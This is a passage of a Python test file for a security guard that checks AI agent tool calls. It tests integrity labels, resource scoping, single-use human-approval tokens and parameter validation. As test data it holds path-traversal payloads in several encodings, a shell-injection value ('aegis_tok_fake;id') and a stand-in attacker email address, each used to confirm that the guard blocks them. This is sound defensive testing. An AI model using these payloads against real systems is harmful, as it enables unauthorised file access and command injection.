    def test_first_match_wins(self) -> None:
        rule = _scoped_rule(
            resource_scope_rules=(
                ResourceScopeRule(
                    param_name="resource",
                    match_glob="acme/*",
                    override_confidentiality=Confidentiality.SECRET,
                ),
                ResourceScopeRule(
                    param_name="resource",
                    match_glob="acme/private-*",
                    override_confidentiality=Confidentiality.PUBLIC,
                ),
            )
        )
        effective = resolve_effective_rule(
            rule, {"resource": "acme/private-core"}
        )
        assert effective.output_label.confidentiality == Confidentiality.SECRET

    def test_non_string_arg_never_matches(self) -> None:
        rule = _scoped_rule()
        assert resolve_effective_rule(rule, {"resource": 123}) is rule
        assert resolve_effective_rule(rule, {"resource": None}) is rule

    def test_missing_param_never_matches(self) -> None:
        rule = _scoped_rule()
        assert resolve_effective_rule(rule, {}) is rule

    def test_match_is_case_insensitive_canonicalized(self) -> None:
        # Phase 7C QA fix: resource identity is casefold-canonicalised
        # so case-variant private resources cannot fall through to
        # the less-restrictive base rule on the read side.
        rule = _scoped_rule()
        effective = resolve_effective_rule(
            rule, {"resource": "acme/Private-core"}
        )
        assert effective is not rule
        assert effective.output_label.confidentiality == Confidentiality.SECRET


class TestPhase7CReadOnlyBibaRelief:
    def _read_rule(self, **overrides: Any) -> ToolPolicyRule:
        kwargs: dict[str, Any] = {
            "server_id": "banking_mcp",
            "tool_name": "get_most_recent_transactions",
            "sink_category": SinkCategory.READ_ONLY,
            "output_label": make_label(
                Confidentiality.PUBLIC, Integrity.TRUSTED_SYSTEM
            ),
            "max_sink_confidentiality": Confidentiality.SECRET,
        }
        kwargs.update(overrides)
        return ToolPolicyRule(**kwargs)

    def test_tainted_read_with_default_floor_allowed(self) -> None:
        # Default min_sink_integrity (DECLASSIFIED_TYPED) must not
        # block a read from an UNTRUSTED_EXTERNAL context.
        guard = SinkGuard(make_policy_with_rules((self._read_rule(),)))
        session = make_session(
            make_label(Confidentiality.PUBLIC, Integrity.UNTRUSTED_EXTERNAL)
        )
        decision, _audit = guard.evaluate_tool_call(
            session=session,
            server_id="banking_mcp",
            tool_name="get_most_recent_transactions",
            args={"account": "acct-1"},
            vault_entries_by_param={},
        )
        assert decision.action == DecisionAction.ALLOW

    def test_read_with_explicit_trusted_system_floor_still_denied(
        self,
    ) -> None:
        rule = self._read_rule(
            min_sink_integrity=Integrity.TRUSTED_SYSTEM
        )
        guard = SinkGuard(make_policy_with_rules((rule,)))
        session = make_session(
            make_label(Confidentiality.PUBLIC, Integrity.UNTRUSTED_EXTERNAL)
        )
        decision, _audit = guard.evaluate_tool_call(
            session=session,
            server_id="banking_mcp",
            tool_name="get_most_recent_transactions",
            args={"account": "acct-1"},
            vault_entries_by_param={},
        )
        assert decision.action == DecisionAction.DENY
        assert decision.reason_code == "BIBA_INTEGRITY_VIOLATION"

    def test_internal_write_tainted_default_floor_still_blocked(
        self,
    ) -> None:
        rule = ToolPolicyRule(
            server_id="crm_mcp",
            tool_name="sync_record",
            sink_category=SinkCategory.INTERNAL_WRITE,
            output_label=make_label(
                Confidentiality.PUBLIC, Integrity.TRUSTED_SYSTEM
            ),
            max_sink_confidentiality=Confidentiality.CONFIDENTIAL,
        )
        guard = SinkGuard(make_policy_with_rules((rule,)))
        session = make_session(
            make_label(Confidentiality.PUBLIC, Integrity.UNTRUSTED_EXTERNAL)
        )
        decision, _audit = guard.evaluate_tool_call(
            session=session,
            server_id="crm_mcp",
            tool_name="sync_record",
            args={"to": f"cfo@{INTERNAL_DOMAIN}", "text": "hi"},
            vault_entries_by_param={},
        )
        assert decision.action == DecisionAction.DENY
        assert decision.reason_code == "BIBA_INTEGRITY_VIOLATION"


class TestPhase7CTaintedDecisionHitl:
    def _guard_and_session(
        self, *, anchored: bool = True
    ) -> tuple[SinkGuard, SessionSecurityState, dict[str, str]]:
        hitl_rule = SLACK_RULE.model_copy(
            update={"require_hitl_on_tainted_write": True}
        )
        guard = SinkGuard(make_policy_with_rules((hitl_rule,)))
        session = make_session(
            make_label(Confidentiality.INTERNAL, Integrity.UNTRUSTED_EXTERNAL),
            prompt_spans={"#general"} if anchored else set(),
        )
        return guard, session, {"channel": "#general", "text": "hello"}

    def test_anchored_tainted_write_without_token_requires_hitl(
        self,
    ) -> None:
        guard, session, args = self._guard_and_session()
        decision, audit = guard.evaluate_tool_call(
            session=session,
            server_id="devops_mcp",
            tool_name="post_slack_internal",
            args=args,
            vault_entries_by_param={},
        )
        assert decision.action == DecisionAction.REQUIRE_HITL
        assert (
            decision.reason_code == "L3_TAINTED_DECISION_HITL_REQUIRED"
        )
        assert decision.triggered_invariants == (
            "L3_TAINTED_DECISION_HITL_REQUIRED",
        )
        assert_audit(
            decision,
            audit,
            session,
            server_id="devops_mcp",
            tool_name="post_slack_internal",
        )

    def test_anchored_tainted_write_with_valid_token_allowed(self) -> None:
        guard, session, args = self._guard_and_session()
        token = guard.approval_token(
            session.session_id, "devops_mcp", "post_slack_internal", args
        )
        decision, _audit = guard.evaluate_tool_call(
            session=session,
            server_id="devops_mcp",
            tool_name="post_slack_internal",
            args=args,
            vault_entries_by_param={},
            hitl_approval_token=token,
        )
        assert decision.action == DecisionAction.ALLOW

    def test_valid_token_then_unanchored_still_denied(self) -> None:
        guard, session, args = self._guard_and_session(anchored=False)
        token = guard.approval_token(
            session.session_id, "devops_mcp", "post_slack_internal", args
        )
        decision, _audit = guard.evaluate_tool_call(
            session=session,
            server_id="devops_mcp",
            tool_name="post_slack_internal",
            args=args,
            vault_entries_by_param={},
            hitl_approval_token=token,
        )
        assert decision.action == DecisionAction.DENY
        assert decision.reason_code == "L3_UNANCHORED_ACTION_DENIED"

    def test_flag_off_tainted_write_allowed_as_before(self) -> None:
        guard, session, args = self._guard_and_session()
        plain_rule = SLACK_RULE.model_copy(
            update={"require_hitl_on_tainted_write": False}
        )
        guard = SinkGuard(make_policy_with_rules((plain_rule,)))
        decision, _audit = guard.evaluate_tool_call(
            session=session,
            server_id="devops_mcp",
            tool_name="post_slack_internal",
            args=args,
            vault_entries_by_param={},
        )
        assert decision.action == DecisionAction.ALLOW


class TestPhase7CCrossResourceBoundary:
    def test_scope_matched_secret_write_denied_cross_resource(
        self,
    ) -> None:
        rule = _scoped_rule()
        guard = SinkGuard(make_policy_with_rules((rule,)))
        session = make_session(
            make_label(Confidentiality.PUBLIC, Integrity.TRUSTED_USER)
        )
        vault_entry = VaultEntry(
            handle="990000001",
            raw_value="95000",
            label=make_label(
                Confidentiality.SECRET, Integrity.TRUSTED_SYSTEM
            ),
            provenance=PROV,
            surrogate_format=SurrogateFormat.INTEGER,
        )
        decision, audit = guard.evaluate_tool_call(
            session=session,
            server_id="crm_mcp",
            tool_name="sync_record",
            args={"resource": "acme/private-core", "body": "990000001"},
            vault_entries_by_param={"body": [vault_entry]},
        )
        assert decision.action == DecisionAction.DENY
        assert (
            decision.reason_code == "L3_CROSS_RESOURCE_BOUNDARY_DENIED"
        )
        assert decision.triggered_invariants[0] == (
            "L3_CROSS_RESOURCE_BOUNDARY_DENIED"
        )
        assert audit.details["effective_sink_category"] == "external_egress"



class TestCanonicalResourceScoping:
    @pytest.mark.parametrize(
        "payload",
        [
            "acme/public-docs/../private-core",
            "acme/%2e%2e/private-core",
            "acme/%2E%2E/private-core",
            "acme/%252e%252e/private-core",
            "acme\\..\\private-core",
            "acme/./public-docs",
            "acme/%00/private-core",
        ],
    )
    def test_traversal_identifiers_rejected(self, payload: str) -> None:
        normalized, err = normalize_resource_identifier(payload)
        assert normalized is None
        assert err == "L3_RESOURCE_TRAVERSAL_DENIED"

    def test_normalization_decodes_and_unifies_separators(self) -> None:
        assert normalize_resource_identifier("acme\\public-docs") == (
            "acme/public-docs",
            None,
        )
        assert normalize_resource_identifier("acme/%70ublic-docs") == (
            "acme/public-docs",
            None,
        )

    def test_segment_glob_star_does_not_cross_slash(self) -> None:
        assert segment_glob_match("acme/a/b", "acme/*") is False
        assert segment_glob_match("acme/a", "acme/*") is True
        assert segment_glob_match("acme/a/b", "acme/**") is True
        assert segment_glob_match("acme/a/b", "acme/**/b") is True
        assert segment_glob_match("ACME/A", "acme/*") is True
        assert segment_glob_match("acme/private-core", "acme/private-*") is True

    def test_match_exact_list(self) -> None:
        rule = _scoped_rule(
            resource_scope_rules=(
                ResourceScopeRule(
                    param_name="resource",
                    match_exact=("acme/public-docs-v2",),
                    override_confidentiality=Confidentiality.SECRET,
                ),
            )
        )
        effective = resolve_effective_rule(rule, {"resource": "acme/public-docs-v2"})
        assert effective is not rule
        assert effective.output_label.confidentiality == Confidentiality.SECRET
        variant = resolve_effective_rule(rule, {"resource": "ACME\\PUBLIC-DOCS-V2"})
        assert variant is not rule
        assert resolve_effective_rule(rule, {"resource": "acme/public-docs"}) is rule

    def test_match_exact_and_glob_both_supported(self) -> None:
        rule = _scoped_rule(
            resource_scope_rules=(
                ResourceScopeRule(
                    param_name="resource",
                    match_exact=("acme/public-docs-v2",),
                    match_glob="acme/other-*",
                    override_confidentiality=Confidentiality.SECRET,
                ),
            )
        )
        assert (
            resolve_effective_rule(rule, {"resource": "acme/public-docs-v2"})
            is not rule
        )
        assert resolve_effective_rule(rule, {"resource": "acme/other-x"}) is not rule
        assert resolve_effective_rule(rule, {"resource": "acme/nope"}) is rule

    def test_traversal_never_matches_scope_rule(self) -> None:
        rule = _scoped_rule()
        assert (
            resolve_effective_rule(
                rule, {"resource": "acme/public-docs/../private-core"}
            )
            is rule
        )

    @pytest.mark.parametrize(
        "payload",
        [
            "acme/public-docs/../private-core",
            "acme/%2e%2e/private-core",
            "acme\\..\\private-core",
            "acme/%252e%252e/private-core",
        ],
    )
    def test_evaluate_traversal_denied(self, payload: str) -> None:
        guard = SinkGuard(make_policy_with_rules((_scoped_rule(),)))
        session = make_session(
            make_label(Confidentiality.PUBLIC, Integrity.TRUSTED_USER)
        )
        decision, _audit = guard.evaluate_tool_call(
            session=session,
            server_id="crm_mcp",
            tool_name="sync_record",
            args={"resource": payload},
            vault_entries_by_param={},
        )
        assert decision.action == DecisionAction.DENY
        assert decision.reason_code == "L3_RESOURCE_TRAVERSAL_DENIED"
        assert decision.triggered_invariants == ("L3_RESOURCE_TRAVERSAL_DENIED",)


class TestSurrogateMembership:
    def test_fake_surrogate_not_exempt_from_domain_check(self) -> None:
        assert _codes(
            validate(
                "aegis_tok_ab12cd34ef56ab12",
                allowed_domains=("example.com",),
            )
        ) == ["L3_PARAM_DOMAIN_NOT_ALLOWED"]
        assert _codes(
            validate("123456789", allowed_domains=("example.com",))
        ) == ["L3_PARAM_DOMAIN_NOT_ALLOWED"]

    def test_fake_token_leaf_with_shell_meta_blocked(self) -> None:
        assert _codes(
            validate("aegis_tok_fake;id", forbid_shell_meta=True)
        ) == ["L3_PARAM_SHELL_INJECTION"]
        assert _codes(
            validate("aegis_tok_fake", allowed_domains=("example.com",))
        ) == ["L3_PARAM_DOMAIN_NOT_ALLOWED"]

    def test_real_handle_in_vault_handles_exempt(self) -> None:
        handle = "aegis_tok_ab12cd34ef56ab12"
        assert (
            validate(
                handle,
                forbid_shell_meta=True,
                allowed_domains=("example.com",),
                regex_pattern=r"[0-9]+",
                vault_handles={handle},
            )
            == []
        )

    def test_real_handle_via_session_vault_exempt(self) -> None:
        handle = "aegis_tok_ab12cd34ef56ab12"
        entry = VaultEntry(
            handle=handle,
            raw_value="raw-secret-value",
            label=make_label(),
            provenance=PROV,
        )
        session = make_session(make_label(), vault={handle: entry})
        assert (
            validate(
                handle,
                forbid_shell_meta=True,
                allowed_domains=("example.com",),
                regex_pattern=r"[0-9]+",
                session=session,
            )
            == []
        )


class TestSingleUseLeases:
    def _guard_and_session(
        self, *, field: str = "require_hitl_when_tainted"
    ) -> tuple[SinkGuard, SessionSecurityState, dict[str, str]]:
        hitl_rule = SLACK_RULE.model_copy(update={field: True})
        guard = SinkGuard(
            make_policy_with_rules((hitl_rule,)), hitl_secret="lease-test-secret"
        )
        session = make_session(
            make_label(Confidentiality.INTERNAL, Integrity.UNTRUSTED_EXTERNAL),
            prompt_spans={"#general"},
        )
        return guard, session, {"channel": "#general", "text": "hello"}

    def _evaluate(
        self,
        guard: SinkGuard,
        session: SessionSecurityState,
        args: dict[str, str],
        token: str | None = None,
    ) -> Any:
        decision, _audit = guard.evaluate_tool_call(
            session=session,
            server_id="devops_mcp",
            tool_name="post_slack_internal",
            args=args,
            vault_entries_by_param={},
            hitl_approval_token=token,
        )
        return decision

    def test_valid_token_allows_once_then_replay_rejected(self) -> None:
        guard, session, args = self._guard_and_session()
        token = guard.approval_token(
            session.session_id, "devops_mcp", "post_slack_internal", args
        )
        assert self._evaluate(guard, session, args, token).action == DecisionAction.ALLOW
        replay = self._evaluate(guard, session, args, token)
        assert replay.action == DecisionAction.REQUIRE_HITL
        assert replay.reason_code == "L3_HITL_TOKEN_REPLAYED"
        assert replay.triggered_invariants == ("L3_HITL_TOKEN_REPLAYED",)

    def test_expired_lease_rejected(self) -> None:
        guard, session, args = self._guard_and_session()
        _lease, token = guard.issue_lease(
            session.session_id,
            "devops_mcp",
            "post_slack_internal",
            args,
            ttl_s=60,
        )
        object.__setattr__(_lease, "expires_at", 0.0)
        _payload = (
            f"{_lease.nonce}|{_lease.session_id}|{_lease.server_id}|"
            f"{_lease.tool_name}|{_lease.canonical_args_sha256}|{_lease.expires_at}"
        )
        object.__setattr__(
            _lease,
            "signature",
            hmac.new(
                guard._secret_bytes(), _payload.encode(), hashlib.sha256
            ).hexdigest(),
        )
        token = f"{_lease.nonce}.{_lease.signature}"
        decision = self._evaluate(guard, session, args, token)
        assert decision.action == DecisionAction.REQUIRE_HITL
        assert decision.reason_code == "L3_HITL_TOKEN_EXPIRED"
        assert decision.triggered_invariants == ("L3_HITL_TOKEN_EXPIRED",)

    def test_issue_lease_rejects_non_positive_or_non_finite_ttl(self) -> None:
        guard, session, args = self._guard_and_session()
        for bad in (0, -1, float("inf"), float("nan"), True):
            with pytest.raises(ValueError):
                guard.issue_lease(
                    session.session_id,
                    "devops_mcp",
                    "post_slack_internal",
                    args,
                    ttl_s=bad,
                )

    def test_args_mismatch_rejected_and_burns_lease(self) -> None:
        guard, session, args = self._guard_and_session()
        token = guard.approval_token(
            session.session_id, "devops_mcp", "post_slack_internal", args
        )
        changed = {"channel": "#general", "text": "different"}
        mismatch = self._evaluate(guard, session, changed, token)
        assert mismatch.action == DecisionAction.REQUIRE_HITL
        assert mismatch.reason_code == "L3_HITL_ARGS_MISMATCH"
        # Signature-valid mismatch burns the lease (no probing):
        # presenting the originally bound args now also fails.
        after = self._evaluate(guard, session, args, token)
        assert after.action == DecisionAction.REQUIRE_HITL
        assert after.reason_code == "L3_HITL_TOKEN_REPLAYED"

    def test_malformed_token_reports_args_mismatch(self) -> None:
        guard, session, args = self._guard_and_session()
        decision = self._evaluate(guard, session, args, "not-a-lease-token")
        assert decision.action == DecisionAction.REQUIRE_HITL
        assert decision.reason_code == "L3_HITL_ARGS_MISMATCH"

    def test_valid_token_allows_tainted_write_once(self) -> None:
        guard, session, args = self._guard_and_session(
            field="require_hitl_on_tainted_write"
        )
        _lease, token = guard.issue_lease(
            session.session_id,
            "devops_mcp",
            "post_slack_internal",
            args,
            source="elicitation",
        )
        assert self._evaluate(guard, session, args, token).action == DecisionAction.ALLOW
        replay = self._evaluate(guard, session, args, token)
        assert replay.action == DecisionAction.REQUIRE_HITL
        assert replay.reason_code == "L3_HITL_TOKEN_REPLAYED"

    def test_issue_lease_format_and_registry(self) -> None:
        guard, session, args = self._guard_and_session()
        lease, token = guard.issue_lease(
            session.session_id,
            "devops_mcp",
            "post_slack_internal",
            args,
            source="elicitation",
        )
        assert token == f"{lease.nonce}.{lease.signature}"
        assert guard._leases[lease.nonce] is lease
        assert lease.source == "elicitation"
        assert lease.session_id == session.session_id
        assert 299 < (lease.expires_at - lease.issued_at) < 301

    def test_canonical_args_sha256(self) -> None:
        expected = hashlib.sha256(
            json.dumps(
                {"a": "x", "b": 2},
                sort_keys=True,
                separators=(",", ":"),
                ensure_ascii=False,
            ).encode()
        ).hexdigest()
        assert canonical_args_sha256({"b": 2, "a": "x"}) == expected
        assert canonical_args_sha256({"a": "x"}) != expected
        marker = object()
        fallback = canonical_args_sha256({"a": marker})
        assert len(fallback) == 64
        assert len(canonical_args_sha256({1: "a", "b": 2})) == 64
        assert len(canonical_args_sha256({"a": "x" + chr(0xD800) + "y"})) == 64
        assert canonical_args_sha256({"a": marker}) == fallback


class TestDropinElicitationEscalation:
    def _guard(self) -> SinkGuard:
        rule = EMAIL_RULE.model_copy(
            update={"min_sink_integrity": Integrity.UNTRUSTED_EXTERNAL}
        )
        return SinkGuard(make_policy_with_rules((rule,)))

    def _evaluate_email(self, guard: SinkGuard, session: Any, **kwargs: Any) -> Any:
        decision, _audit = guard.evaluate_tool_call(
            session=session,
            server_id="finance_hr_mcp",
            tool_name="send_email",
            args={"to": "attacker@evil.example.com", "body": "hello"},
            vault_entries_by_param={},
            **kwargs,
        )
        return decision

    def test_no_user_prompt_unanchored_requires_elicitation(self) -> None:
        guard = self._guard()
        session = make_session(
            make_label(Confidentiality.PUBLIC, Integrity.UNTRUSTED_EXTERNAL),
            has_user_prompt=False,
        )
        decision = self._evaluate_email(guard, session)
        assert decision.action == DecisionAction.REQUIRE_HITL
        assert decision.reason_code == "L3_DROPIN_ELICITATION_REQUIRED"
        assert decision.triggered_invariants == ("L3_DROPIN_ELICITATION_REQUIRED",)

    def test_no_user_prompt_with_valid_lease_allowed(self) -> None:
        guard = self._guard()
        session = make_session(
            make_label(Confidentiality.PUBLIC, Integrity.UNTRUSTED_EXTERNAL),
            has_user_prompt=False,
        )
        args = {"to": "attacker@evil.example.com", "body": "hello"}
        _lease, token = guard.issue_lease(
            session.session_id,
            "finance_hr_mcp",
            "send_email",
            args,
            source="elicitation",
        )
        decision = self._evaluate_email(guard, session, hitl_approval_token=token)
        assert decision.action == DecisionAction.ALLOW

    def test_user_prompt_unanchored_still_denied(self) -> None:
        guard = self._guard()
        session = make_session(
            make_label(Confidentiality.PUBLIC, Integrity.UNTRUSTED_EXTERNAL),
            has_user_prompt=True,
        )
        decision = self._evaluate_email(guard, session)
        assert decision.action == DecisionAction.DENY
        assert decision.reason_code == "L3_UNANCHORED_ACTION_DENIED"

    def test_no_user_prompt_invalid_token_reports_lease_reason(self) -> None:
        guard = self._guard()
        session = make_session(
            make_label(Confidentiality.PUBLIC, Integrity.UNTRUSTED_EXTERNAL),
            has_user_prompt=False,
        )
        decision = self._evaluate_email(
            guard, session, hitl_approval_token="bogus-token"
        )
        assert decision.action == DecisionAction.REQUIRE_HITL
        assert decision.reason_code == "L3_HITL_ARGS_MISMATCH"


def test_normalize_deep_encoding_and_params_traversal_denied():
    for raw in (
        "%2525252e%2525252e/secret",
        "..;/secret",
        "%c0%ae%c0%ae/secret",
    ):
        normalized, err = normalize_resource_identifier(raw)
        assert normalized is None, raw
        assert err == "L3_RESOURCE_TRAVERSAL_DENIED", raw


def test_normalize_ten_layer_encoding_denied():
    deep = "%" + "25" * 9 + "2e"
    raw = deep * 2 + "/secret"
    normalized, err = normalize_resource_identifier(raw)
    assert normalized is None
    assert err == "L3_RESOURCE_TRAVERSAL_DENIED"


def test_canonical_args_sha256_cyclic_and_deep_no_raise():
    cyclic: dict = {}
    cyclic["self"] = cyclic
    assert len(canonical_args_sha256(cyclic)) == 64
    deep: object = 1
    for _ in range(3000):
        deep = [deep]
    assert len(canonical_args_sha256({"a": deep})) == 64


def test_normalize_mixed_deep_encoding_denied():
    s = "%25%32%65"
    for _ in range(8):
        s = s.replace("%", "%25")
    normalized, err = normalize_resource_identifier(s * 2 + "/secret")
    assert normalized is None
    assert err == "L3_RESOURCE_TRAVERSAL_DENIED"


def test_canonical_args_sha256_bad_str_never_raises():
    class BadStr:
        def __str__(self):
            raise RuntimeError("boom")

    assert len(canonical_args_sha256({"a": BadStr()})) == 64


def test_canonical_args_sha256_bad_str_key_never_raises():
    class BadStrKey:
        def __str__(self):
            raise RuntimeError("boom")

    assert len(canonical_args_sha256({BadStrKey(): 1})) == 64
    assert len(canonical_args_sha256({(BadStrKey(), "x"): 1})) == 64
    cyclic: dict = {}
    cyclic[BadStrKey()] = cyclic
    assert len(canonical_args_sha256(cyclic)) == 64
